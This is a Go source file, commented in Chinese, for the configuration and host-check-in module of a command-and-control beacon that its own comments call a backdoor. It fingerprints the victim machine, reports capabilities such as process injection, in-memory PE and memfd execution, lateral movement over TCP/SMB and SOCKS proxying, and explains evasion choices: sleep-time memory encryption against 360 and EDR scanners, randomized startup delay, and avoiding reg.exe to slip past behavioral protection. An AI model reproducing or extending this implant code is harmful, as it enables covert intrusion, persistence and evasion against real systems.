package main

import (
	"crypto/sha256"
	"encoding/base64"
	"encoding/hex"
	"encoding/json"
	"fmt"
	"net"
	"os"
	"os/user"
	"path/filepath"
	"runtime"
	"strings"
	"time"

	"xuantong/tcpproto"
)

// config 是 beacon.json 的结构。
type config struct {
	// ListenerAddr 是监听器数据面地址（host:port）。
	ListenerAddr string `json:"listener_addr"`
	// PSK 是 32 字节预共享密钥的 hex 文本，必须与监听器 tcp.json 里的 psk 一致。
	PSK string `json:"psk"`
	// BeaconID 是可选的手工指定主机标识；为空则按主机指纹派生。
	BeaconID string `json:"beacon_id,omitempty"`
	// SleepSeconds 是心跳/轮询间隔（秒），缺省 5。
	SleepSeconds int `json:"sleep_seconds,omitempty"`
	// JitterPercent 是心跳抖动百分比（0-90），缺省 20（省略时由 applyDefaults 补）。
	// 显式写 0 表示关闭抖动（jittered 在 pct=0 时原样返回）；靠 UnmarshalJSON 里的
	// jitterProvided 区分「省略」与「显式 0」。
	JitterPercent int `json:"jitter_percent,omitempty"`
	// jitterProvided 记录 JSON 里是否显式出现 jitter_percent（不参与序列化）。
	jitterProvided bool
	// DisableSleepMask 关闭「睡眠混淆」（Windows x64 默认开启）。
	//
	// 睡眠期间把自身映像加密、醒来再解回，可对抗 360/EDR 的内存扫描；排障或
	// 与不兼容环境联调时可用本开关（或环境变量 XT_NO_SLEEP_MASK=1）关闭。
	DisableSleepMask bool `json:"disable_sleep_mask,omitempty"`
	// SleepMaskHeap 是睡眠混淆的堆加密模式（Windows x64）：
	//
	//	auto（缺省）/ full / needles / off；也可用环境变量 XT_SLEEP_MASK_HEAP 覆盖。
	//   - auto（1.9.2 起）：采用 needles（只加密敏感字符串所在页，安全优先）；
	//   - full：强制全私有堆加密（显式 opt-in；可能把新起线程栈一并加密）；
	//   - needles：只加密敏感字符串（PSK/C2 地址/主机名等）所在页；
	//   - off：只加密映像节（第一轮行为）。
	SleepMaskHeap string `json:"sleep_mask_heap,omitempty"`
	// StartupDelaySeconds 是首次回连前的随机延迟基数（秒，缺省 2）。
	//
	// 打散「进程启动后立刻外联」的行为特征；实际延迟在 0.75x~1.25x 之间抖动。
	StartupDelaySeconds int `json:"startup_delay_seconds,omitempty"`
	// Remark 是随上线信息上报的初始备注。
	Remark string `json:"remark,omitempty"`
	// FileNode 是 0xA8 插件取件所需的文件节点信息。
	//
	// 任务内容只带数据面地址与一次性凭据，**不带路由**：路由属于后门的部署配置
	// （由安装器 / 操作员在接入时写入），0xA8 固定使用 RAPI[1]（插件拉取路由）。
	FileNode fileNodeConfig `json:"file_node,omitempty"`
	// Lateral 是横向链路配置（叶子或父级角色）。
	//
	// 叶子（role=leaf）：链接路标识与密钥，控制面经链路接入监听器，不再直连。
	// 父级（role=parent）：只声明「可作父级」，中继参数全部来自 0xB6 任务内容。
	Lateral lateralConfig `json:"lateral,omitempty"`
}

// UnmarshalJSON 在标准解码之外记录 jitter_percent 是否显式出现。
//
// 为什么需要：JitterPercent 是 int，标准解码无法区分「省略」与「显式 0」，而两者
// 语义不同：
//   - 省略：沿用文档/生成器缺省值 20（applyDefaults 补）；
//   - 显式 0：操作员明确要求关闭抖动（jittered 在 pct=0 时原样返回）。
//
// 用别名类型避免递归调用本方法；再用 map 探针只查键是否存在（config JSON 很小，
// 只在启动装载时执行一次）。
func (c *config) UnmarshalJSON(data []byte) error {
	type plain config
	if err := json.Unmarshal(data, (*plain)(c)); err != nil {
		return err
	}
	var probe map[string]json.RawMessage
	if err := json.Unmarshal(data, &probe); err != nil {
		return err
	}
	_, c.jitterProvided = probe["jitter_percent"]
	return nil
}

// lateralConfig 是 beacon.json 的横向链路段。
type lateralConfig struct {
	// Role 是本后门在链路中的角色：leaf（内网叶子）/ parent（出口父级）。
	Role string `json:"role,omitempty"`
	// LinkID 是链路标识（32 位十六进制）。
	LinkID string `json:"link_id,omitempty"`
	// LinkKey 是 per-link 链路密钥（64 位十六进制）。
	//
	// 叶子必须持有它才能与监听器节点完成 xt-lateral/v1 握手；父级**不持有**
	// 它（父级只搬字节，不解密链路）。
	LinkKey string `json:"link_key,omitempty"`
	// Transport 是横向传输：tcp（本后门只实现 TCP）/ smb。
	Transport string `json:"transport,omitempty"`
	// Direction 是方向：bind（叶子监听、父级拨入）/ reverse（父级监听、叶子拨出）。
	Direction string `json:"direction,omitempty"`
	// Address 是叶子侧地址：bind 时是叶子自己的监听地址，reverse 时是父级的地址。
	Address string `json:"address,omitempty"`
}

// 横向角色取值。
const (
	// lateralRoleLeaf 是内网叶子：控制面经链路接入监听器。
	lateralRoleLeaf = "leaf"
	// lateralRoleParent 是出口父级：按 0xB6 建立中继，替叶子把字节搬到监听器。
	lateralRoleParent = "parent"
)

// embeddedConfig 是编译期注入的配置（base64 编码的 JSON）。
//
// 监听器节点编译的横向叶子载荷必须**自带** link_key：它是一个要落到目标机、
// 交给操作员投放的产物，不可能再配一份旁置的 beacon.json。编译时由节点用
// `-overlay` 把 config_default.go 替换成带真实值的副本。
//
// 注入的配置优先于配置文件：载荷的链路参数是编译期事实，配置文件里的旧值
// 不该把它覆盖掉。
var embeddedConfig = embeddedConfigValue

// fileNodeConfig 是文件节点数据面配置。
type fileNodeConfig struct {
	// PluginRoute 是插件拉取路由（RAPI[1]，形如 /<前缀>/<uuid>）。
	PluginRoute string `json:"plugin_route,omitempty"`
	// PushRoute 是文件回传路由（RAPI[2]）。
	//
	// 为什么与 PluginRoute 分开：平台的数据面路由数组按**方向**分槽
	// （RAPI[0] 通用拉取、RAPI[1] 插件拉取、RAPI[2] 推送回传），文件节点对每个
	// 下标挂的是不同 handler。用拉取路由去发推送帧会被当成畸形请求拒掉。
	// 未配置时 0xA6 如实报「未配置文件回传路由」，不拿拉取路由顶替。
	PushRoute string `json:"push_route,omitempty"`
}

// 缺省值。
const (
	defaultSleepSeconds  = 5
	defaultJitterPercent = 20
	maxJitterPercent     = 90
)

// override 是命令行对配置的临时覆盖（不落盘）。
type override struct {
	listener string
	psk      string
	sleep    int
}

// loadConfig 读取（或首次生成）beacon.json，并应用命令行覆盖。
//
// 首次生成时 listener_addr 与 psk 必须由命令行给出——它们无法凭空推断，
// 让程序自己猜一个地址只会产生「静默连不上」的排障黑洞。
func loadConfig(path string, over override) (*config, bool, error) {
	if strings.TrimSpace(embeddedConfig) != "" {
		cfg, err := decodeEmbeddedConfig(embeddedConfig)
		if err != nil {
			return nil, false, err
		}
		cfg.applyDefaults()
		applyOverride(cfg, over)
		return cfg, false, nil
	}
	if raw, err := os.ReadFile(path); err == nil {
		var cfg config
		if err := json.Unmarshal(raw, &cfg); err != nil {
			return nil, false, fmt.Errorf("%s 不是合法 JSON：%w", path, err)
		}
		cfg.applyDefaults()
		applyOverride(&cfg, over)
		return &cfg, false, nil
	} else if !os.IsNotExist(err) {
		return nil, false, fmt.Errorf("读取 %s 失败：%w", path, err)
	}
	return parseConfigFlags(path, over)
}

// applyOverride 把命令行覆盖写进配置（只影响内存）。
func applyOverride(cfg *config, over override) {
	if over.listener != "" {
		cfg.ListenerAddr = strings.TrimSpace(over.listener)
	}
	if over.psk != "" {
		cfg.PSK = strings.TrimSpace(over.psk)
	}
	if over.sleep > 0 {
		cfg.SleepSeconds = over.sleep
	}
}

// applyDefaults 补齐缺省项。
func (c *config) applyDefaults() {
	if c.SleepSeconds <= 0 {
		c.SleepSeconds = defaultSleepSeconds
	}
	// jitter_percent 省略时补缺省 20，与 `-init` 写出的配置、builder 注入的配置
	// 以及文档口径一致（否则固定间隔轮询，主机同时上线时容易形成高峰）。
	// 显式 0 保留「关闭抖动」语义：是否出现由 UnmarshalJSON 的 jitterProvided 记录。
	if !c.jitterProvided && c.JitterPercent <= 0 {
		c.JitterPercent = defaultJitterPercent
	}
	if c.JitterPercent < 0 {
		c.JitterPercent = 0
	}
	if c.JitterPercent > maxJitterPercent {
		c.JitterPercent = maxJitterPercent
	}
	c.ListenerAddr = strings.TrimSpace(c.ListenerAddr)
	c.PSK = strings.TrimSpace(c.PSK)
}

// decodeEmbeddedConfig 解析编译期注入的配置（base64 的 JSON）。
//
// 注入内容是编译产物的一部分，写错了就是编译事故而不是运行期事故：直接报错
// 退出，不要退回读配置文件——那会让操作员以为载荷生效了。
func decodeEmbeddedConfig(raw string) (*config, error) {
	blob, err := base64.StdEncoding.DecodeString(strings.TrimSpace(raw))
	if err != nil {
		return nil, fmt.Errorf("编译期注入的配置不是合法 base64：%w", err)
	}
	var cfg config
	if err := json.Unmarshal(blob, &cfg); err != nil {
		return nil, fmt.Errorf("编译期注入的配置不是合法 JSON：%w", err)
	}
	return &cfg, nil
}

// validateLateral 校验横向链路段。
//
// 叶子必须给出完整的链路参数（标识、密钥、传输、方向、地址）——缺任何一项都
// 建不起链路，不如在启动期报错。父级只需声明角色：它的中继参数全部来自
// 0xB6 任务内容。
func (c *config) validateLateral() error {
	lc := c.Lateral
	switch lc.Role {
	case "":
		return nil
	case lateralRoleParent:
		return nil
	case lateralRoleLeaf:
		if !isHexLen(lc.LinkID, 32) {
			return fmt.Errorf("横向 link_id 必须是 32 位十六进制")
		}
		if !isHexLen(lc.LinkKey, 64) {
			return fmt.Errorf("横向 link_key 必须是 64 位十六进制")
		}
		if lc.Transport != "tcp" && lc.Transport != "smb" {
			return fmt.Errorf("横向传输非法：%q", lc.Transport)
		}
		if lc.Direction != "bind" && lc.Direction != "reverse" {
			return fmt.Errorf("横向方向非法：%q", lc.Direction)
		}
		if strings.TrimSpace(lc.Address) == "" {
			return fmt.Errorf("横向地址不能为空")
		}
		return nil
	default:
		return fmt.Errorf("横向角色非法：%q", lc.Role)
	}
}

// isHexLen 判断 s 是否是长度恰为 n 的十六进制串（大小写均可）。
func isHexLen(s string, n int) bool {
	if len(s) != n {
		return false
	}
	_, err := hex.DecodeString(s)
	return err == nil
}

// parseConfigFlags 在首次运行时按命令行值生成配置文件。
//
// 缺 listener_addr 时回落到 127.0.0.1:27901（本地联调用），但会明确告警：
// 真实投放时必须写成监听器的可达地址。
func parseConfigFlags(path string, over override) (*config, bool, error) {
	cfg := &config{
		ListenerAddr:  strings.TrimSpace(over.listener),
		PSK:           strings.TrimSpace(over.psk),
		SleepSeconds:  defaultSleepSeconds,
		JitterPercent: defaultJitterPercent,
	}
	cfg.applyDefaults()
	if cfg.ListenerAddr == "" {
		cfg.ListenerAddr = "127.0.0.1:27901"
	}
	if cfg.PSK == "" {
		return nil, false, fmt.Errorf("首次运行需要 -psk <监听器 tcp.json 的 psk>（或先手工写好 %s）", path)
	}
	if _, err := tcpproto.ParsePSK(cfg.PSK); err != nil {
		return nil, false, fmt.Errorf("PSK 非法：%w", err)
	}
	if err := saveConfig(path, cfg); err != nil {
		return nil, false, err
	}
	return cfg, true, nil
}

// saveConfig 写配置文件（0600：含 PSK）。
func saveConfig(path string, cfg *config) error {
	out, err := json.MarshalIndent(cfg, "", "  ")
	if err != nil {
		return err
	}
	out = append(out, '\n')
	if dir := filepath.Dir(path); dir != "" && dir != "." {
		if err := os.MkdirAll(dir, 0o755); err != nil {
			return fmt.Errorf("创建配置目录失败：%w", err)
		}
	}
	return os.WriteFile(path, out, 0o600)
}

// buildHostInfo 采集本机信息，生成上线报文。
//
// beacon_id 由「主机名 + 机器唯一标识」派生：同一台机器重启、换网络、换进程、
// 换运行账户都得到同一个标识，否则每次上线都会被监听器当成新主机，操作员
// 看到一堆幽灵记录（派生式刻意不含运行账户——以 SYSTEM 计划任务运行的 beacon
// 与交互式会话账户不同，掺入账户会让同一台机器在台账里变成两台）。
func buildHostInfo(cfg *config) (tcpproto.HostInfo, error) {
	hostname, err := os.Hostname()
	if err != nil || hostname == "" {
		hostname = "unknown"
	}
	username := currentUser()
	machineID := machineGUID()
	beaconID := cfg.BeaconID
	if beaconID == "" {
		beaconID = deriveBeaconID(hostname, machineID)
	}
	caps, err := tcpprotoCaps(cfg)
	if err != nil {
		return tcpproto.HostInfo{}, err
	}
	return tcpproto.HostInfo{
		ID:        beaconID,
		BeaconID:  beaconID,
		Hostname:  hostname,
		Username:  username,
		OsVersion: osVersion(),
		OsType:    osType(),
		Cpu:       runtime.GOARCH,
		LocalIP:   localIP(cfg.ListenerAddr),
		// RemoteIP 是**出口 IP**，由监听器按连接口径填写（直连登记节点看到的对端
		// IP，横向叶子登记父级的出口 IP）。后门自报恒为 "none"——它无从知道自
		// 己在链路上以哪个地址出现，这是平台内置后门的权威口径
		// （beacons/http/*/core/send.go:51/57）。
		RemoteIP: "none",
		// CodeType 是**编译语言**，不是架构（架构在 cpu 字段里）。平台内置后门
		// 恒报 "Golang"；此前的实现误填 runtime.GOARCH，主机详情页的「编译语言」
		// 会显示成 amd64。
		CodeType:       "Golang",
		SleepTime:      fmt.Sprintf("%d", cfg.SleepSeconds),
		AliveTime:      0,
		Remark:         cfg.Remark,
		CurrentProcess: fmt.Sprintf("%d", os.Getpid()),
		Caps:           caps,
		JitterPercent:  cfg.JitterPercent,
	}, nil
}

// deriveBeaconID 派生稳定主机标识：SHA-256(hostname|machine) 前 32 hex。
//
// **不掺入运行账户**：beacon 常以 SYSTEM 计划任务运行，与交互式登录会话的
// 账户不同。把 username 混进派生式会让同一台机器在两种上下文里派生出两个
// beacon_id，master 台账里就变成两台主机（spec/beacon-development.md §4：
// beacon id 必须跨进程重启稳定，同一主机重复上线不能变成新主机）。
//
// machineID 缺失时退回 hostname——此时同一台机器换 hostname 会被当作新主机，
// 但那比「换个账户就换台机器」好得多。
func deriveBeaconID(hostname, machineID string) string {
	if machineID == "" {
		machineID = hostname
	}
	sum := sha256.Sum256([]byte(hostname + "|" + machineID))
	return hex.EncodeToString(sum[:16])
}

// tcpprotoCaps 返回本后门如实声明的能力标识。
//
// 只声明真正实现的能力：声明了做不到会让对应操作必然失败，做得到不声明则
// 对应操作对 master 不可见（fail-closed）。
//
//   - file_cred_v1 / file_proto_v2：文件面完整实现——0xA8 插件取件、0xA5
//     文件投递（拉取落地）、0xA6 文件回传（推送）共用同一条凭据握手与
//     fsproto v2 链路，三者都是真实现；
//   - bof_pe_v1：windows/amd64 上实现了 bof-pe 的进程内映射与导出调用；
//   - proc_inject_v1 / proc_clone_v1：windows/amd64 与 windows/386 均支持；
//     x64 后门可注入 x64 与 WOW64 x86 目标，386 后门只注入 x86 目标；
//   - proc_arch_v1：进程快照按目标进程实际架构上报 x86/x64（注入编排据此
//     自动选择 amd64 或 386 载荷）；
//   - linux_memfd_v1：Linux 上 elf 插件经 memfd 不落盘执行；
//   - dp_key_v1：能接收并使用终端面会话密钥（0xB3 第 2 段 32 位 hex）——
//     后门直连 pty_worker 的终端 WebSocket，Windows 用管道 cmd.exe、
//     Linux 用真实 PTY 承载超级终端（见 terminal*.go）；
//   - lateral_leaf_v1：横向链路叶子角色（控制面经链路接入监听器）；
//   - lateral_parent_v1：横向链路父级角色（0xB6 字节搬运）；
//   - lateral_tcp_v1 / lateral_smb_v1：横向传输能力；
//   - plugin_ctl_v1：0xAB 插件治理（运行中插件登记表 + list / kill）。
func tcpprotoCaps(cfg *config) (string, error) {
	caps := []string{
		"proc_list_v2", "file_cred_v1", "file_proto_v2", "plugin_ctl_v1", "dp_key_v1",
		// proc_kill_v1：实现 0xAA（终止进程，见 procops*.go）。
		"proc_kill_v1",
		// proxy_stream_key_v1 / proxy_socks_v1：实现 0xB5 端口转发的
		// per-stream 密钥与 SOCKS5 动态目标（见 forward.go）。
		"proxy_stream_key_v1", "proxy_socks_v1",
	}
	switch runtime.GOOS {
	case "windows":
		// 进程快照逐进程上报实际架构，供 master 自动选择注入载荷位宽。
		caps = append(caps, "proc_arch_v1")
		if runtime.GOARCH == "amd64" {
			caps = append(caps, "bof_pe_v1")
		}
		if runtime.GOARCH == "amd64" || runtime.GOARCH == "386" {
			// 0xA3 / 0xB4：x64 与 386 均实现；x64 后门还能向 WOW64 x86
			// 目标注入 PE32（见 reflectload_pe32_windows.go）。
			caps = append(caps, "proc_inject_v1", "proc_clone_v1")
		}
	case "linux":
		caps = append(caps, "linux_memfd_v1")
	}
	switch cfg.Lateral.Role {
	case lateralRoleLeaf:
		caps = append(caps, "lateral_leaf_v1")
		if cfg.Lateral.Transport == "smb" {
			caps = append(caps, "lateral_smb_v1")
		} else {
			caps = append(caps, "lateral_tcp_v1")
		}
	case lateralRoleParent:
		caps = append(caps, "lateral_parent_v1", "lateral_tcp_v1")
	}
	return strings.Join(caps, ","), nil
}

// currentUser 取当前用户名（含域名前缀时保留原样）。
func currentUser() string {
	if u, err := user.Current(); err == nil && u.Username != "" {
		return u.Username
	}
	for _, key := range []string{"USERNAME", "USER"} {
		if v := os.Getenv(key); v != "" {
			return v
		}
	}
	return "unknown"
}

// machineGUID 取主机唯一标识：Windows 用 MachineGuid，其它平台用 machine-id。
func machineGUID() string {
	if runtime.GOOS == "windows" {
		if guid := windowsMachineGUID(); guid != "" {
			return guid
		}
		return ""
	}
	for _, path := range []string{"/etc/machine-id", "/var/lib/dbus/machine-id"} {
		if raw, err := os.ReadFile(path); err == nil {
			if v := strings.TrimSpace(string(raw)); v != "" {
				return v
			}
		}
	}
	return ""
}

// windowsMachineGUID 通过 reg 查询 MachineGuid（不引第三方注册表库，
// 保持 go 1.20 纯标准库约束）。
func windowsMachineGUID() string {
	return registryValue(`HKLM\SOFTWARE\Microsoft\Cryptography`, "MachineGuid")
}

// registryValue 的 Windows 实现见 registry_windows.go（纯 Win32 API，无子进程）。
// 不用 reg.exe：360 等行为防护会因「powershell 拉 reg.exe」终止宿主进程。

// osType 返回控制面使用的系统类型（windows / linux / darwin）。
func osType() string { return runtime.GOOS }

// osVersion 返回可读的系统版本串。
//
// Windows 上不用 `ver`：中文版的输出是 GBK 字节，而主机信息要经 JSON 进 proto
// 的 string 字段（必须是 UTF-8），GBK 中文会被替换成 U+FFFD。这里改读注册表里的
// 版本号（纯 ASCII），稳定且跨语言环境一致。
func osVersion() string {
	switch runtime.GOOS {
	case "windows":
		version := registryValue(`HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion`, "CurrentVersion")
		build := registryValue(`HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion`, "CurrentBuild")
		switch {
		case version != "" && build != "":
			return "Windows " + version + "." + build
		case version != "":
			return "Windows " + version
		}
		return "Windows"
	case "linux":
		if raw, err := os.ReadFile("/etc/os-release"); err == nil {
			for _, line := range strings.Split(string(raw), "\n") {
				if strings.HasPrefix(line, "PRETTY_NAME=") {
					return strings.Trim(strings.TrimPrefix(line, "PRETTY_NAME="), `"`)
				}
			}
		}
		return "Linux"
	}
	return runtime.GOOS
}

// 本机出口 IP 的探测口径（对齐平台内置后门 GetLocalIp）。
const (
	// localIPProbe 是平台内置后门的出口 IP 探测目标（UDP 拨号，不真正发包）。
	localIPProbe = "www.baidu.com:80"
	// localIPProbeTimeout 是探测的连接（含域名解析）超时。
	localIPProbeTimeout = 3 * time.Second
	// localIPUnknown 是取不到出口 IP 时的哨兵值：平台口径是「未知」而不是空串，
	// 前端会把它显示成「未知」，而不是让操作员以为字段没上报。
	localIPUnknown = "未知"
	// localIPFallbackProbe 是首选目标解析失败时的回退探测地址：字面量 IP 不需要
	// DNS，纯隔离网络（无域名解析）里也能拿到本机出口 IP。
	localIPFallbackProbe = "8.8.8.8:80"
)

// localIP 取本机出口 IP；失败返回「未知」。
//
// 口径与平台内置后门一致：UDP 拨号探测（不真正发包），目标 www.baidu.com:80，
// 超时 3 秒，失败返回「未知」（beacons/http/*/core/send.go 的 GetLocalIp）。
//
// 与平台的一处**增强**：平台在域名解析失败时直接给「未知」，这里再用字面量地址
// 探测一次。隔离网络里没有 DNS 是常态，只按平台口径写会让主机列表的主地址退化成
// 主机标识前缀——操作员看不到这台机器的 IP。
func localIP(probe ...string) string {
	first := localIPProbe
	if len(probe) > 0 && strings.TrimSpace(probe[0]) != "" {
		// 优先用监听器地址探测出口 IP：只让内核查一次路由表，不产生外部 DNS/报文，
		// 避免 beacon 一上线就向公网域名发 DNS（行为防护的常见特征）。
		first = probe[0]
	}
	if ip := probeLocalIP(first); ip != "" {
		return ip
	}
	if ip := probeLocalIP(localIPFallbackProbe); ip != "" {
		return ip
	}
	return localIPUnknown
}

// probeLocalIP 拨一个 UDP 地址并返回本端 IP；失败返回空串。
//
// UDP 的 Dial 不做任何报文往返，只让内核按路由表选出出口地址——即使目标不可
// 达也能拿到本机出口 IP。
func probeLocalIP(addr string) string {
	conn, err := net.DialTimeout("udp", addr, localIPProbeTimeout)
	if err != nil {
		return ""
	}
	defer conn.Close()
	ua, ok := conn.LocalAddr().(*net.UDPAddr)
	if !ok || ua.IP == nil || ua.IP.IsUnspecified() {
		return ""
	}
	return ua.IP.String()
}
